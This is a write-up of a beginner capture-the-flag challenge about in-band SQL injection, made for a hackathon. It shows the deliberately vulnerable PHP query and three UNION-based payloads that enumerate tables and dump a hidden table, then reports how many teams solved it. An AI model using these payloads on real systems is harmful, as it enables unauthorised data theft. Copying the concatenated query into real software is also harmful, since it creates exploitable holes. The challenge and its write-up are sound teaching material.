# Info Leak (AKA Warehouse)
This is a CTF challenge I made for Spyhack's CTF, a side challenge on MIS' Spyhack event handled by Hackchester. This challenge involves in-band SQL injection to leak data from the database.<br>
Though I initially named it Info Leak, this was just a working name. Eventually, I settled on the name Warehouse and gave it this description:<br>
`
We've received an anonymous tip-off about a particular warehouse potentially being a front for an adverserial intelligence organisation. Counterintel is asking if you can find anything on their website.
`
## Setup
Setting up the server requires adding/modifying a few files:
<ul>
  <li>db_root_password.txt, which should be set to any password of your choice</li>
  <li>.env, which should be set to db_root_password=[password], matching the password from db_root_password.txt</li>
</ul>

## Intended solution
Since index.php creates an SQL query by concatenating POST data into a query, as seen below, the site is vulnerable to SQL injection.<br>
`
$sql = "SELECT productName, stock FROM Products WHERE productName LIKE '%" . $_POST['search'] . "%'";
`<br>
The following queries will then reveal the hidden table, UndercoverAgents, its fields, and its contents respectively:
<ul>
  <li>abc' UNION SELECT table_name, 2 FROM information_schema.tables;#</li>
  <li>abc' UNION SELECT column_name, 2 FROM information_schema.columns WHERE table_name = UndercoverAgents;#</li>
  <li>abc' UNION SELECT alias, realIdentity FROM UndercoverAgents;#</li>
</ul><br>
The flag is in the realIdentity column of the only row in the UnderCoverAgents table, so these queries are sufficient to solve the challenge.

## Evaluation
### Intentions
Because the target audience for this was the turnout of Spyhack, which was primarily a hackathon, I designed it as a textbook example of SQL injection,
so that participants unfamiliar with cybersecurity or CTFs would be able to learn about SQL injection and complete the challenge. Given this audience,
I expected that this would be a medium-low difficulty challenge for them.

### Outcomes
Out of 23 teams, 10 solved it. This suggests that participants did find this to be a medium-low difficulty challenge, particularly as some of these teams were largely inactive
(i.e., 4 teams solved only one of the easiest two challenges and no others). Whether these were by more experienced CTF players or people who learned about SQL injection
as a result of the challenge is harder to analyse, but having met and spoken to many of them, it seems to have been a mix moderately favouring less experienced hackers.<br>
With all this in mind, I would say that this challenge was successful and well-received!
